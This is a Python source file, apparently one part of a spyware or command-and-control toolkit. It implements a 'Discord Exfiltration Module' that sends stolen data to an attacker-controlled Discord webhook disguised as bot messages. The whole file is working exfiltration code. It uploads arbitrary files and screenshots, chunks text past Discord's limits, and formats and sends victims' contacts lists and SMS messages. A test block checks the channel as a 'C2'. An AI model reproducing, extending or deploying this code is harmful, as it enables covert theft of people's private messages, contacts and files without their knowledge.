#!/usr/bin/env python3
"""
:((: Discord Exfiltration Module
Data goes to Discord webhooks (looks like bot messages)
"""

import requests
import json
import time
import os
import base64

class DiscordExfil:
    def __init__(self, config_file="configs/settings.json"):
        """Initialize with Discord webhook from config"""
        self.load_config(config_file)
        self.session = requests.Session()
        
    def load_config(self, config_file):
        """Load Discord configuration"""
        try:
            with open(config_file, 'r') as f:
                config = json.load(f)
                discord_config = config.get('discord', {})
                
            self.webhook = discord_config.get('webhook', '')
            
            if not self.webhook:
                print(":((: [Discord] No webhook URL found in config")
        except Exception as e:
            print(f":((: [Discord] Failed to load config: {e}")
            
    def test_webhook(self):
        """Test if webhook works"""
        try:
            data = {'content': ':)) :((: Discord exfil test successful'}
            r = self.session.post(self.webhook, json=data)
            return r.status_code == 204
        except:
            return False
            
    def send_file(self, file_path, filename=None, caption=""):
        """Send a file to Discord"""
        if not os.path.exists(file_path):
            print(f":((: [Discord] File not found: {file_path}")
            return False
            
        if not filename:
            filename = os.path.basename(file_path)
            
        try:
            with open(file_path, 'rb') as f:
                files = {'file': (filename, f)}
                data = {'content': f":((: | {caption}"}
                r = self.session.post(self.webhook, files=files, data=data)
                return r.status_code == 200
        except Exception as e:
            print(f":((: [Discord] Failed to send file: {e}")
            return False
            
    def send_text(self, text, title="Data"):
        """Send text data as a code block"""
        if not text:
            return False
            
        # Discord has 2000 char limit, split into chunks
        chunks = [text[i:i+1900] for i in range(0, len(text), 1900)]
        
        for i, chunk in enumerate(chunks):
            try:
                data = {'content': f"**{title}** (Part {i+1}/{len(chunks)})\n```\n{chunk}\n```"}
                r = self.session.post(self.webhook, json=data)
                if r.status_code != 204:
                    return False
                time.sleep(1)  # Rate limit avoidance
            except Exception as e:
                print(f":((: [Discord] Failed to send chunk: {e}")
                return False
                
        return True
        
    def send_json(self, data_dict, title="Structured Data"):
        """Send JSON data"""
        return self.send_text(json.dumps(data_dict, indent=2), title)
        
    def send_screenshot(self, image_bytes, filename="screenshot.png", caption=""):
        """Send raw image bytes as file"""
        try:
            # Save temporarily
            temp_path = f"/tmp/{filename}" if os.name == 'posix' else f"C:\\Windows\\Temp\\{filename}"
            with open(temp_path, 'wb') as f:
                f.write(image_bytes)
                
            # Send it
            result = self.send_file(temp_path, filename, caption)
            
            # Clean up
            try:
                os.remove(temp_path)
            except:
                pass
                
            return result
        except Exception as e:
            print(f":((: [Discord] Failed to send screenshot: {e}")
            return False
            
    def send_contacts(self, contacts_list):
        """Format and send contacts"""
        formatted = "\n".join([f"{c.get('name', 'Unknown')}: {c.get('number', 'No number')}" 
                              for c in contacts_list])
        return self.send_text(formatted, "📱 Contacts Dump")
        
    def send_sms(self, sms_list):
        """Format and send SMS messages"""
        formatted = "\n".join([f"[{s.get('date', 'Unknown')}] {s.get('address', 'Unknown')}: {s.get('body', '')}" 
                              for s in sms_list[:50]])  # Limit to 50
        return self.send_text(formatted, "💬 SMS Messages")

# Test if run directly
if __name__ == "__main__":
    exfil = DiscordExfil()
    
    if exfil.test_webhook():
        print(":)) [Discord] Webhook working")
        exfil.send_text("Test message from :((: C2", "Test")
    else:
        print(":(( [Discord] Webhook failed - check URL")